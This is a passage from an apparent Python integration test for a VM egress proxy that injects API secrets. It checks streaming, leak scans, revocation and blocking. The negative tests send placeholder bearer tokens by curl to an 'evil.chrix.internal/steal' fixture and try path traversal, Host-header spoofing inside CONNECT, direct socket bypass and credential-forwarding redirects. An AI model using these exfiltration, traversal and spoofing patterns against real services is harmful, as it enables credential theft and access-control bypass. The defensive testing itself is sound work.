                 f"expected 8 SSE frames + [DONE], got {len(sse_frames)}: {sse_frames}")
            # Check upstream received EXACT real OpenAI secret & JSON body
            with api_state["lock"]:
                post_reqs = [x for x in api_state["requests"] if x["path"] == "/v1/chat/completions" and x["method"] == "POST"]
            need(len(post_reqs) == 1, f"expected 1 POST to /v1/chat/completions, got {len(post_reqs)}")
            need(post_reqs[0]["headers"].get("authorization") == f"Bearer {REAL_OPENAI}",
                 "upstream did not receive injected real OpenAI Bearer token")
            need('"f22-test"' in post_reqs[0]["body"], f"upstream POST body mismatch: {post_reqs[0]['body']}")

            # Verify streaming (timestamps on guest receive side show progressive arrival, not buffered)
            stream_py = (
                "import ssl, time, urllib.request\n"
                "ctx = ssl.create_default_context(cafile='/run/chrix-session/ca-bundle.pem')\n"
                f"opener = urllib.request.build_opener(urllib.request.ProxyHandler({{'https': '{proxy_url}'}}), urllib.request.HTTPSHandler(context=ctx))\n"
                f"req = urllib.request.Request('https://api.chrix.internal:{api_port}/v1/chat/completions', data=b'{{}}', headers={{'Authorization': 'Bearer {PH_OPENAI}', 'Content-Type': 'application/json'}})\n"
                "t0 = time.monotonic(); ts = []\n"
                "with opener.open(req, timeout=15) as resp:\n"
                "    for raw in resp:\n"
                "        if raw.startswith(b'data: {'):\n"
                "            ts.append(round((time.monotonic() - t0) * 1000, 1))\n"
                "print('TS', len(ts), ts[0], ts[-1], round(ts[-1] - ts[0], 1))\n"
            )
            r_stream_lat = runner.exec_guest_py(env_name, stream_py)
            need(r_stream_lat.returncode == 0 and "TS 8 " in r_stream_lat.stdout,
                 f"Python streaming check failed: rc={r_stream_lat.returncode} out={r_stream_lat.stdout} err={r_stream_lat.stderr}")
            ts_parts = r_stream_lat.stdout.strip().split()
            sse_span_ms = float(ts_parts[-1])
            need(sse_span_ms >= 150.0, f"SSE frames arrived all at once ({sse_span_ms}ms), possible buffering!")

            # T2.2: vault:anth -> x-api-key (no prefix) + env:F22_HOST_ENV_TOKEN -> x-env-token
            r_anth = runner.exec_guest(
                env_name,
                f"curl -sS --max-time 10 --cacert /run/chrix-session/ca-bundle.pem -x '{proxy_url}' "
                f"-X POST -H 'x-api-key: {PH_ANTH}' -d 'hello-anth' https://api.chrix.internal:{api_port}/v1/messages",
            )
            need(r_anth.returncode == 0 and '"ok": true' in r_anth.stdout, f"x-api-key injection failed: {r_anth.stdout} {r_anth.stderr}")

            r_envtok = runner.exec_guest(
                env_name,
                f"curl -sS --max-time 10 --cacert /run/chrix-session/ca-bundle.pem -x '{proxy_url}' "
                f"-H 'x-env-token: {PH_ENV_TOK}' https://api.chrix.internal:{api_port}/v1/envcheck",
            )
            need(r_envtok.returncode == 0 and '"ok": true' in r_envtok.stdout, f"env: token injection failed: {r_envtok.stdout} {r_envtok.stderr}")

            # T2.3: Selective MITM — non-secret allowlisted partner.chrix.internal uses pure TCP tunnel!
            # Guest passes ONLY fixture-ca.pem (NOT egress-ca.pem!) — if proxy MITM'd partner, TLS verify would FAIL!
            r_partner = runner.exec_guest(
                env_name,
                f"curl -sS --max-time 10 --cacert /run/chrix-session/fixture-ca.pem -x '{proxy_url}' "
                f"https://partner.chrix.internal:{partner_port}/hello",
            )
            need(r_partner.returncode == 0 and '"ok": true' in r_partner.stdout,
                 f"allowlisted non-secret blind tunnel failed (possible unexpected MITM): rc={r_partner.returncode} out={r_partner.stdout} err={r_partner.stderr}")

            results["suites"]["suite2_positive_injection"] = {
                "pass": True,
                "sseFrames": 8,
                "sseWallSec": round(sse_wall, 3),
                "sseFirstToLastMs": sse_span_ms,
                "vaultBearerOk": True,
                "vaultXApiKeyOk": True,
                "envHeaderOk": True,
                "selectiveMitmBlindTunnelOk": True,
            }
            print(f"[PASS] Suite 2: HTTPS/SSE 8 frames streamed (span={sse_span_ms}ms), vault:+env: headers injected, non-secret host blind-tunneled")

            # ================================================================
            # Suite 3: Zero Guest, Worker & Net-Helper Secret Leakage Audit
            # ================================================================
            print("\n=== Suite 3: Zero Guest & Worker/Net-Helper Leakage Audit ===")
            # Scan guest env, ALL /proc/*/environ, /run, /tmp, /home, /root, /etc for any secret fragment
            leak_py = (
                "import os, glob\n"
                f"needles = {[s.encode() for s in ALL_REAL_SECRETS]!r}\n"
                "hits = []\n"
                "def scan_bytes(src, data):\n"
                "    for nd in needles:\n"
                "        if nd in data:\n"
                "            hits.append(src)\n"
                "            return\n"
                "scan_bytes('env', repr(dict(os.environ)).encode())\n"
                "proc_scanned = 0\n"
                "for p in glob.glob('/proc/[0-9]*/environ'):\n"
                "    try:\n"
                "        with open(p, 'rb') as f: scan_bytes(p, f.read()); proc_scanned += 1\n"
                "    except OSError: pass\n"
                "files_scanned = 0\n"
                "for root_dir in ('/run', '/tmp', '/home', '/root', '/etc'):\n"
                "    if not os.path.isdir(root_dir): continue\n"
                "    for dp, _, fns in os.walk(root_dir):\n"
                "        for fn in fns:\n"
                "            fp = os.path.join(dp, fn)\n"
                "            try:\n"
                "                st = os.lstat(fp)\n"
                "                if not (os.path.isfile(fp) and not os.path.islink(fp)) or st.st_size > 2*1024*1024: continue\n"
                "                with open(fp, 'rb') as f: scan_bytes(fp, f.read()); files_scanned += 1\n"
                "            except OSError: pass\n"
                "print(f'SCAN proc={proc_scanned} files={files_scanned} hits={len(hits)} detail={hits}')\n"
            )
            r_leak = runner.exec_guest_py(env_name, leak_py)
            need(r_leak.returncode == 0, f"guest leak scan script failed: {r_leak.stderr}")
            need("hits=0 " in r_leak.stdout, f"REAL SECRET FOUND IN GUEST! {r_leak.stdout}")
            m_scan = re.search(r"proc=(\d+) files=(\d+) hits=(\d+)", r_leak.stdout)
            need(m_scan is not None and int(m_scan.group(1)) >= 3 and int(m_scan.group(2)) >= 50,
                 f"leak scan scanned too few targets: {r_leak.stdout}")

            # Inspect Windows host Chrix.Worker.exe & chrix-net.exe command lines
            proc_cmds = inspect_host_process_cmdlines()
            need(len(proc_cmds["Chrix.Worker.exe"]) >= 1 and len(proc_cmds["chrix-net.exe"]) >= 1,
                 f"expected live Worker and chrix-net processes: {proc_cmds}")
            for pname, cmds in proc_cmds.items():
                for cl in cmds:
                    assert_no_real_secret(cl, f"host {pname} CommandLine")

            results["suites"]["suite3_zero_leak_audit"] = {
                "pass": True,
                "guestProcsScanned": int(m_scan.group(1)),
                "guestFilesScanned": int(m_scan.group(2)),
                "guestLeakHits": 0,
                "workerCmdlineLeakHits": 0,
                "netHelperCmdlineLeakHits": 0,
            }
            print(f"[PASS] Suite 3: Zero leaks across {m_scan.group(1)} guest /proc/*/environ, {m_scan.group(2)} guest files, Worker & chrix-net cmdlines")

            # ================================================================
            # Suite 4: Negative Enforcement & L2/L3 Direct Bypass Fail-Closed
            # ================================================================
            print("\n=== Suite 4: Unauthorized Domain, Path, CA, Spoofing & L2/L3 Direct Bypass ===")
            # T4.1: Unauthorized domain HTTPS + HTTP -> 403, ZERO TCP accepts at evil
            r_evil_https = runner.exec_guest(
                env_name,
                f"curl -sS -o /dev/null -w '%{{http_code}}' --max-time 10 --cacert /run/chrix-session/ca-bundle.pem "
                f"-x '{proxy_url}' -H 'Authorization: Bearer {PH_OPENAI}' https://evil.chrix.internal:{evil_port}/steal || true",
            )
            need(evil_state["tcp_accepts"] == 0, f"evil server received TCP accept on HTTPS! count={evil_state['tcp_accepts']}")
            r_evil_http = runner.exec_guest(
                env_name,
                f"curl -sS -o /dev/null -w '%{{http_code}}' --max-time 10 "
                f"-x '{proxy_url}' -H 'Authorization: Bearer {PH_OPENAI}' http://evil.chrix.internal:{evil_port}/steal",
            )
            need(r_evil_http.stdout.strip() == "403", f"expected 403 for evil HTTP, got {r_evil_http.stdout!r}")
            need(evil_state["tcp_accepts"] == 0, f"evil server received TCP accept on HTTP! count={evil_state['tcp_accepts']}")

            # T4.2: Path prefix & path traversal on authorized host api.chrix.internal -> 403/400, 0 upstream /admin hits
            for label, bad_path in [
                ("unmatched-prefix", "/admin/secret"),
                ("dotdot-traversal", "/v1/../admin/secret"),
                ("encoded-traversal", "/v1/%2e%2e/admin/secret"),
            ]:
                r_bp = runner.exec_guest(
                    env_name,
                    f"curl -sS --path-as-is -o /dev/null -w '%{{http_code}}' --max-time 10 "
                    f"--cacert /run/chrix-session/ca-bundle.pem -x '{proxy_url}' "
                    f"-H 'Authorization: Bearer {PH_OPENAI}' 'https://api.chrix.internal:{api_port}{bad_path}'",
                )
                code = r_bp.stdout.strip()
                need(code in ("400", "403"), f"{label} expected 400/403, got {code!r} err={r_bp.stderr}")
            with api_state["lock"]:
                admin_hits = [x for x in api_state["requests"] if "admin" in x["path"]]
            need(len(admin_hits) == 0, f"upstream /admin was reached! {admin_hits}")

            # T4.3: Wrong placeholder does NOT trigger secret injection
            r_wrong_ph = runner.exec_guest(
                env_name,
                f"curl -sS -o /dev/null -w '%{{http_code}}' --max-time 10 --cacert /run/chrix-session/ca-bundle.pem "
                f"-x '{proxy_url}' -H 'Authorization: Bearer not-the-placeholder' "
                f"https://api.chrix.internal:{api_port}/v1/chat/completions",
            )
            need(r_wrong_ph.stdout.strip() == "401", f"expected 401 for wrong placeholder (no injection), got {r_wrong_ph.stdout!r}")

            # T4.4: Untrusted upstream CA fails closed (502), untrusted server gets 0 HTTP requests / 0 secrets
            r_untr = runner.exec_guest(
                env_name,
                f"curl -sS -o /dev/null -w '%{{http_code}}' --max-time 10 --cacert /run/chrix-session/ca-bundle.pem "
                f"-x '{proxy_url}' -H 'Authorization: Bearer {PH_OPENAI}' "
                f"https://untrusted.chrix.internal:{untrusted_port}/v1/test",
            )
            need(r_untr.stdout.strip() == "502", f"expected 502 on untrusted upstream cert, got {r_untr.stdout!r}")
            need(len(untrusted_state["requests"]) == 0, f"untrusted upstream received HTTP request! {untrusted_state['requests']}")

            # T4.5: L2/L3 direct bypass blocked immediately by chrix-net.exe egress_filter.go (TCP RST|ACK -> ECONNREFUSED)
            t_byp0 = time.monotonic()
            r_byp = runner.exec_guest(
                env_name,
                f"python3 -c \"import errno, socket; s=socket.socket(); s.settimeout(4.0); "
                f"rc=s.connect_ex(('{HOST_GATEWAY_IP}', {evil_port})); print('ERRNO', rc, errno.errorcode.get(rc, '?'))\"",
            )
            byp_ms = round((time.monotonic() - t_byp0) * 1000.0, 1)
            need("ECONNREFUSED" in r_byp.stdout, f"expected immediate ECONNREFUSED on direct bypass, got: {r_byp.stdout} {r_byp.stderr}")
            need(evil_state["tcp_accepts"] == 0, f"evil server received direct TCP accept! count={evil_state['tcp_accepts']}")

            # T4.6: Host-header spoofing inside TLS CONNECT tunnel -> 421 Misdirected Request
            spoof_py = (
                f"import socket, ssl\n"
                f"s = socket.create_connection(('{HOST_GATEWAY_IP}', {st['port']}), timeout=5)\n"
                f"s.sendall(b'CONNECT api.chrix.internal:{api_port} HTTP/1.1\\r\\nHost: api.chrix.internal:{api_port}\\r\\n\\r\\n')\n"
                f"resp = s.recv(4096)\n"
                f"assert b'200 ' in resp, resp\n"
                f"ctx = ssl.create_default_context(cafile='/run/chrix-session/ca-bundle.pem')\n"
                f"ts = ctx.wrap_socket(s, server_hostname='api.chrix.internal')\n"
                f"ts.sendall(b'GET /v1/chat/completions HTTP/1.1\\r\\nHost: evil.chrix.internal:{evil_port}\\r\\nAuthorization: Bearer {PH_OPENAI}\\r\\nConnection: close\\r\\n\\r\\n')\n"
                f"out = ts.recv(4096).decode('utf-8', 'replace')\n"
                f"print(out.splitlines()[0] if out else 'EMPTY')\n"
            )
            r_spoof = runner.exec_guest_py(env_name, spoof_py)
            need("421" in r_spoof.stdout, f"expected 421 on Host mismatch inside CONNECT, got: {r_spoof.stdout} {r_spoof.stderr}")
            need(evil_state["tcp_accepts"] == 0, f"evil server accepted on spoof! count={evil_state['tcp_accepts']}")

            results["suites"]["suite4_negative_fail_closed"] = {
                "pass": True,
                "evilTcpAccepts": evil_state["tcp_accepts"],
                "adminPathBlocked": True,
                "traversalBlocked": True,
                "wrongPlaceholderNotInjected": True,
                "untrustedUpstreamBlocked502": True,
                "directBypassEconnrefusedMs": byp_ms,
                "hostSpoofBlocked421": True,
            }
            print(f"[PASS] Suite 4: Unauthorized domain (0 TCP accepts), path/traversal/CA/spoof blocked, direct bypass ECONNREFUSED ({byp_ms}ms)")

            # ================================================================
            # Suite 5: 302 Redirect Zero Credential Leakage
            # ================================================================
            print("\n=== Suite 5: 302 Redirect Zero Credential Leakage ===")
            # T5.1: 302 api -> evil (even with curl -L --location-trusted!)
            r_red_evil = runner.exec_guest(
                env_name,
                f"curl -sS -i -L --location-trusted --max-time 10 --cacert /run/chrix-session/ca-bundle.pem "
                f"-x '{proxy_url}' -H 'Authorization: Bearer {PH_OPENAI}' "
                f"https://api.chrix.internal:{api_port}/v1/redirect-evil || true",
            )
            need("302 Found" in r_red_evil.stdout, f"expected 302 returned to client: {r_red_evil.stdout[:300]}")
            need(evil_state["tcp_accepts"] == 0, f"302 redirect reached evil server! accepts={evil_state['tcp_accepts']}")

            # T5.2: 302 api -> allowlisted non-secret partner (HTTPS) with curl -L --location-trusted
            r_red_p = runner.exec_guest(
                env_name,
                f"curl -sS -L --location-trusted --max-time 10 --cacert /run/chrix-session/ca-bundle.pem "
                f"-x '{proxy_url}' -H 'Authorization: Bearer {PH_OPENAI}' "
                f"https://api.chrix.internal:{api_port}/v1/redirect-partner",
            )
            need(r_red_p.returncode == 0 and '"path": "/landing"' in r_red_p.stdout,
                 f"302 to partner HTTPS failed: rc={r_red_p.returncode} out={r_red_p.stdout} err={r_red_p.stderr}")
            with partner_state["lock"]:
                p_land = [x for x in partner_state["requests"] if x["path"] == "/landing"]
            need(len(p_land) == 1, f"expected 1 /landing hit at partner HTTPS, got {len(p_land)}")
            assert_no_real_secret(json.dumps(p_land[0]), "partner HTTPS redirect target")

            # T5.3a: 302 api -> partner (plain HTTP) WITH --location-trusted (hostile client resends placeholder)
            # Proxy detects unauthorized placeholder for partner.chrix.internal and fails closed with 403 (0 hits at partner_http)!
            r_red_ph_lt = runner.exec_guest(
                env_name,
                f"curl -sS -i -L --location-trusted --max-time 10 --cacert /run/chrix-session/ca-bundle.pem "
                f"-x '{proxy_url}' -H 'Authorization: Bearer {PH_OPENAI}' "
                f"https://api.chrix.internal:{api_port}/v1/redirect-partner-http",
            )
            need("403 Forbidden" in r_red_ph_lt.stdout and "not authorized" in r_red_ph_lt.stdout,
                 f"expected 403 fail-closed when --location-trusted sends placeholder to partner HTTP: {r_red_ph_lt.stdout}")
            with partner_http_state["lock"]:
                need(len(partner_http_state["requests"]) == 0,
                     f"partner HTTP should have 0 requests on blocked placeholder redirect: {partner_http_state['requests']}")

            # T5.3b: 302 api -> partner (plain HTTP) with standard `curl -L` (strips Authorization cross-origin) -> 200 OK, 0 secrets
            r_red_ph = runner.exec_guest(
                env_name,
                f"curl -sS -L --max-time 10 --cacert /run/chrix-session/ca-bundle.pem "
                f"-x '{proxy_url}' -H 'Authorization: Bearer {PH_OPENAI}' "
                f"https://api.chrix.internal:{api_port}/v1/redirect-partner-http",
            )
            need(r_red_ph.returncode == 0 and '"path": "/landing"' in r_red_ph.stdout,
                 f"standard 302 to partner HTTP failed: rc={r_red_ph.returncode} out={r_red_ph.stdout} err={r_red_ph.stderr}")
            with partner_http_state["lock"]:
                ph_land = [x for x in partner_http_state["requests"] if x["path"] == "/landing"]
            need(len(ph_land) == 1, f"expected 1 /landing hit at partner HTTP, got {len(ph_land)}")
            assert_no_real_secret(json.dumps(ph_land[0]), "partner HTTP redirect target")
            need(PH_OPENAI not in json.dumps(ph_land[0]),
                 f"placeholder unexpectedly present on standard 302 redirect: {ph_land[0]}")

            results["suites"]["suite5_redirect_zero_leak"] = {
                "pass": True,
                "redirectToEvilTcpAccepts": evil_state["tcp_accepts"],
                "redirectToPartnerHttpsRealSecretLeak": False,
                "redirectToPartnerHttpLocationTrustedBlocked403": True,
                "redirectToPartnerHttpStandardOkZeroLeak": True,
            }
            print("[PASS] Suite 5: 302 redirects to evil (0 accepts) and partner HTTPS/HTTP leaked 0 real secrets (HTTP --location-trusted fail-closed 403)")

            # ================================================================
            # Suite 6: Live `chrix revoke <env> egress` Mid-SSE Instant Cut
            # ================================================================
            print("\n=== Suite 6: Live `chrix revoke <env> egress` Instant Cut ===")
            # Launch long SSE stream in background thread via guest exec
            sse_out_box: dict = {}
            def run_long_sse():
                r = runner.exec_guest(
                    env_name,
                    f"curl -sS -N --max-time 30 --cacert /run/chrix-session/ca-bundle.pem -x '{proxy_url}' "
                    f"-H 'Authorization: Bearer {PH_OPENAI}' "
                    f"https://api.chrix.internal:{api_port}/v1/long-sse > /tmp/long-sse.out 2>/tmp/long-sse.err; echo RC=$?",
                    timeout=35,
                )
                sse_out_box["res"] = r

            sse_thr = threading.Thread(target=run_long_sse, daemon=True)
            sse_thr.start()

            # Wait until guest has received at least 3 SSE frames
            got_frames = 0
            w_dead = time.monotonic() + 12.0
            while time.monotonic() < w_dead:
                r_cnt = runner.exec_guest(env_name, "grep -c '^data: ' /tmp/long-sse.out 2>/dev/null || echo 0", timeout=5)
                try:
                    got_frames = int((r_cnt.stdout.strip().splitlines() or ["0"])[-1])
                except ValueError:
                    got_frames = 0
                if got_frames >= 3:
                    break
                time.sleep(0.15)
            need(got_frames >= 3, f"long-sse did not deliver 3 frames before revoke (got {got_frames})")

            # Issue live `chrix revoke <env> egress`
            t_rev0 = time.monotonic()
            r_rev = runner.run(["revoke", env_name, "egress"])
            need(r_rev.returncode == 0, f"chrix revoke egress failed: rc={r_rev.returncode} err={r_rev.stderr}")
            sse_thr.join(timeout=8.0)
            cut_ms = round((time.monotonic() - t_rev0) * 1000.0, 1)
            need(not sse_thr.is_alive(), "active SSE stream did NOT terminate promptly after `chrix revoke egress`!")
            r_tail = runner.exec_guest(env_name, "cat /tmp/long-sse.out")
            need("[DONE]" not in r_tail.stdout, "long-sse unexpectedly completed [DONE] instead of being cut!")

            # Check egress status post-revoke
            r_st2 = runner.run(["egress", "status", env_name])
            need(r_st2.returncode == 0, f"post-revoke egress status failed: {r_st2.stderr}")
            st2 = json.loads(r_st2.stdout)
            need(st2["enabled"] is False and st2["revoked"] is True and st2["caPem"] == "" and st2["stats"]["activeConnections"] == 0,
                 f"unexpected post-revoke status: {st2}")

            # Verify subsequent proxy request fails immediately, while guest VM remains healthy
            r_after = runner.exec_guest(
                env_name,
                f"curl -sS --max-time 4 --cacert /run/chrix-session/ca-bundle.pem -x '{proxy_url}' "
                f"-H 'Authorization: Bearer {PH_OPENAI}' https://api.chrix.internal:{api_port}/v1/chat/completions",
            )
            need(r_after.returncode != 0, "proxy request unexpectedly succeeded after revoke egress!")
            r_alive = runner.exec_guest(env_name, "echo GUEST_STILL_ALIVE")
            need(r_alive.returncode == 0 and "GUEST_STILL_ALIVE" in r_alive.stdout, "guest died after revoke egress!")

            results["suites"]["suite6_live_revoke_egress"] = {
                "pass": True,
                "framesBeforeRevoke": got_frames,
                "sseCutMs": cut_ms,
                "postRevokeCaCleared": True,
                "postRevokeActiveConns": st2["stats"]["activeConnections"],
                "guestRemainsAlive": True,
            }
            print(f"[PASS] Suite 6: `chrix revoke egress` severed active SSE in {cut_ms}ms after {got_frames} frames, cleared CA & secrets, guest alive")
        finally:
            broker_exit, err_txt = runner.stop_vm(env_name, vm_proc, err_log)
            assert_no_real_secret(err_txt, "strict VM broker stderr")
            if "suite6_live_revoke_egress" in results["suites"]:
                need(broker_exit == 0, f"strict VM brokerExit={broker_exit}:\n{err_txt}")
                need("egressProxy=True" in err_txt, f"missing egressProxy=True in [broker] line:\n{err_txt}")
                results["suites"]["suite6_live_revoke_egress"]["brokerExit"] = broker_exit

        # ====================================================================
        # Suite 7: `inject-only` Mode + Live `chrix revoke <env> network`
        # ====================================================================
        print("\n=== Suite 7: `inject-only` Mode & Live `revoke network` ===")
        env_io = "f22-inject-only"
        r_cr2 = runner.run(["create", env_io, "trusted", "--arch", "amd64", "--cpus", "2", "--ram", "512"])
        need(r_cr2.returncode == 0, f"create {env_io} failed: {r_cr2.stderr}")

        inline_spec = f"openai=vault:openai@api.chrix.internal:{api_port}/v1/#Authorization:Bearer ?cidr=127.0.0.1/32&env=OPENAI_API_KEY"
        vm2, _, err2 = runner.start_vm(
            env_io,
            extra_args=[
                "--egress-mode", "inject-only",
                "--egress-secret", inline_spec,
                "--egress-upstream-ca", str(pki["ca"]),
            ],
        )
        try:
            r_st_io = runner.run(["egress", "status", env_io])
            need(r_st_io.returncode == 0, f"inject-only egress status failed: {r_st_io.stderr}")
            st_io = json.loads(r_st_io.stdout)
            need(st_io["mode"] == "inject-only" and st_io["blockDirectEgress"] is False, f"bad inject-only status: {st_io}")
            stage_guest_ca(runner, env_io, st_io["caPem"], pki["ca"], tmp_dir)
            io_proxy = st_io["proxyUrl"]

            # Matched rule injects real secret
            r_io_ok = runner.exec_guest(
                env_io,
                f"curl -sS --max-time 10 --cacert /run/chrix-session/ca-bundle.pem -x '{io_proxy}' "
                f"-H 'Authorization: Bearer {PH_OPENAI}' https://api.chrix.internal:{api_port}/v1/chat/completions",
            )
            need(r_io_ok.returncode == 0 and "[DONE]" in r_io_ok.stdout, f"inject-only matched host failed: {r_io_ok.stdout} {r_io_ok.stderr}")

            # Non-rule domain passes through in inject-only mode with ZERO real secret injection
            pre_evil = len(evil_state["requests"])
            r_io_pass = runner.exec_guest(
                env_io,
                f"curl -sS --max-time 10 --cacert /run/chrix-session/fixture-ca.pem -x '{io_proxy}' "
                f"-H 'Authorization: Bearer {PH_OPENAI}' https://evil.chrix.internal:{evil_port}/open-pass",
            )
            need(r_io_pass.returncode == 0 and '"ok": true' in r_io_pass.stdout,
                 f"inject-only non-rule passthrough failed: rc={r_io_pass.returncode} out={r_io_pass.stdout} err={r_io_pass.stderr}")
            with evil_state["lock"]:
                new_evil = evil_state["requests"][pre_evil:]
            need(len(new_evil) == 1, f"expected 1 non-rule passthrough hit, got {len(new_evil)}")
            assert_no_real_secret(json.dumps(new_evil[0]), "inject-only non-rule passthrough")

            # Live `chrix revoke <env> network` immediately cuts active SSE AND revokes secret proxy
            sse2_box: dict = {}
            def run_sse2():
                sse2_box["res"] = runner.exec_guest(
                    env_io,
                    f"curl -sS -N --max-time 30 --cacert /run/chrix-session/ca-bundle.pem -x '{io_proxy}' "
                    f"-H 'Authorization: Bearer {PH_OPENAI}' https://api.chrix.internal:{api_port}/v1/long-sse > /tmp/io-sse.out 2>&1; echo RC=$?",
                    timeout=35,
                )
            t2 = threading.Thread(target=run_sse2, daemon=True)
            t2.start()
            w2 = time.monotonic() + 12.0
            f2 = 0
            while time.monotonic() < w2:
                rc2 = runner.exec_guest(env_io, "grep -c '^data: ' /tmp/io-sse.out 2>/dev/null || echo 0", timeout=5)
                try:
                    f2 = int((rc2.stdout.strip().splitlines() or ["0"])[-1])
                except ValueError:
                    f2 = 0
                if f2 >= 2:
                    break
                time.sleep(0.15)
            need(f2 >= 2, f"inject-only long-sse did not deliver 2 frames before revoke network (got {f2})")

            t_rn0 = time.monotonic()
            r_rn = runner.run(["revoke", env_io, "network"])
            need(r_rn.returncode == 0, f"revoke network failed: {r_rn.stderr}")
            t2.join(timeout=8.0)
            net_cut_ms = round((time.monotonic() - t_rn0) * 1000.0, 1)
            need(not t2.is_alive(), "active SSE did not stop after `revoke network`!")

            r_st_rn = runner.run(["egress", "status", env_io])
            st_rn = json.loads(r_st_rn.stdout)
            need(st_rn["revoked"] is True and st_rn["enabled"] is False and st_rn["caPem"] == "",
                 f"revoke network did not revoke secret proxy: {st_rn}")

            results["suites"]["suite7_inject_only_and_revoke_network"] = {
                "pass": True,
                "matchedInjectOk": True,
                "nonRulePassthroughZeroRealSecret": True,
                "revokeNetworkCutMs": net_cut_ms,
                "revokeNetworkAlsoRevokedProxy": True,
            }
            print(f"[PASS] Suite 7: inject-only inline spec ok, non-rule passthrough 0 real secrets, `revoke network` cut SSE in {net_cut_ms}ms")
        finally:
            b2, err2_txt = runner.stop_vm(env_io, vm2, err2)
            assert_no_real_secret(err2_txt, "inject-only broker stderr")
            if "suite7_inject_only_and_revoke_network" in results["suites"]:
                need(b2 == 0, f"inject-only brokerExit={b2}:\n{err2_txt}")
                results["suites"]["suite7_inject_only_and_revoke_network"]["brokerExit"] = b2

        # Cleanup vault secret removal test
        r_rm = runner.run(["secret", "remove", "anth"])
        need(r_rm.returncode == 0 and json.loads(r_rm.stdout)["removed"] is True, f"secret remove failed: {r_rm.stdout}")
        r_chk_rm = runner.run(["secret", "check", "anth"])
        need(r_chk_rm.returncode != 0, "removed secret still reported present")

    results["allPassed"] = True
    if args.report:
        Path(args.report).write_text(json.dumps(results, indent=2) + "\n", encoding="utf-8")
    print("\n=== F2.2 ALL 7 SUITES PASSED ===")
    print(json.dumps(results, indent=2))
    return 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except Exception as exc:
        traceback.print_exc()
        print(f"\n[FAIL] {exc}", file=sys.stderr)
        sys.exit(1)
